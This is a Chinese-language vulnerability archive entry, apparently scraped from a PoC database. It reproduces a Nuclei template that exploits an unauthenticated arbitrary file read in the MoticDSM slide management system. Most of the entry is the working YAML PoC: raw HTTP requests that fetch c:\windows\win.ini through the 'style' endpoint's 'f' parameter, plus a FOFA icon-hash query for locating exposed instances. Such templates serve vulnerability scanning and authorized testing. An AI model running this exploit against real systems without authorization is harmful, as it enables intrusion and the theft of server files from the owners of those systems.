---
title: 'motic-dsm-arbitrary-file-read: MoticDSM - Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: xiamen-motic
product: MoticDSM
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/motic-dsm-arbitrary-file-read.yaml
biupoc_url: https://poc.biu.life/ti/L-gGu7jhveqdizaHqYe-Hs_Qwn1CB6EiEHxe3irGkyI5IjVGGa718NcW6w185f3QdFeExqgrws2E-8-qyzEnEaaOoSdxWXCHaMM
references:
- https://s4e.io/tools/moticdsm-arbitrary-file-read
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.1
- https://github.com/projectdiscovery/nuclei-templates/blob/main/TEMPLATES-STATS.json
---

# motic-dsm-arbitrary-file-read: MoticDSM - Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/L-gGu7jhveqdizaHqYe-Hs_Qwn1CB6EiEHxe3irGkyI5IjVGGa718NcW6w185f3QdFeExqgrws2E-8-qyzEnEaaOoSdxWXCHaMM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：MoticDSM
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Motic Digital Slide Management System style has an arbitrary file reading vulnerability. Unauthenticated attackers can exploit this vulnerability to read important system files, leaving the website in a highly insecure state.

## PoC

```yaml
id: motic-dsm-arbitrary-file-read

info:
  name: MoticDSM - Arbitrary File Read
  author: s4e-io
  severity: high
  description: |
    Motic Digital Slide Management System style has an arbitrary file reading vulnerability. Unauthenticated attackers can exploit this vulnerability to read important system files, leaving the website in a highly insecure state.
  reference:
    - https://blog.csdn.net/qq_41904294/article/details/141219553
    - https://blog.csdn.net/weixin_44337800/article/details/141328430
  metadata:
    verified: true
    max-request: 2
    vendor: xiamen-motic
    product: moticdsm
    fofa-query: icon_hash="617142232"
  tags: moticdsm,lfi,file-read,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /UploadService/Page/ HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'contains(body,"Motic")'
          - 'status_code == 200'
        condition: and
        internal: true

  - raw:
      - |
        GET /UploadService/Page/style?f=c:\windows\win.ini HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body,"bit app support","fonts","extensions")'
          - 'contains(content_type,"text/css")'
          - 'status_code == 200'
        condition: and
# digest: 4a0a00473045022100e0461ba0a3ebef7a3f72ad9e629ebf741c86f644e00250a02115f51fc088b3c0022045ed4649ee01f406bbe38022e1523a89597a74b38f320eb0f052b937aae4be7c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_motic-dsm-arbitrary-file-read-moticdsm-arbitrary-file-read.yaml`](../../pocs/2025/2025_motic-dsm-arbitrary-file-read-moticdsm-arbitrary-file-read.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/motic-dsm-arbitrary-file-read.yaml
- https://s4e.io/tools/moticdsm-arbitrary-file-read
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.1
- https://github.com/projectdiscovery/nuclei-templates/blob/main/TEMPLATES-STATS.json
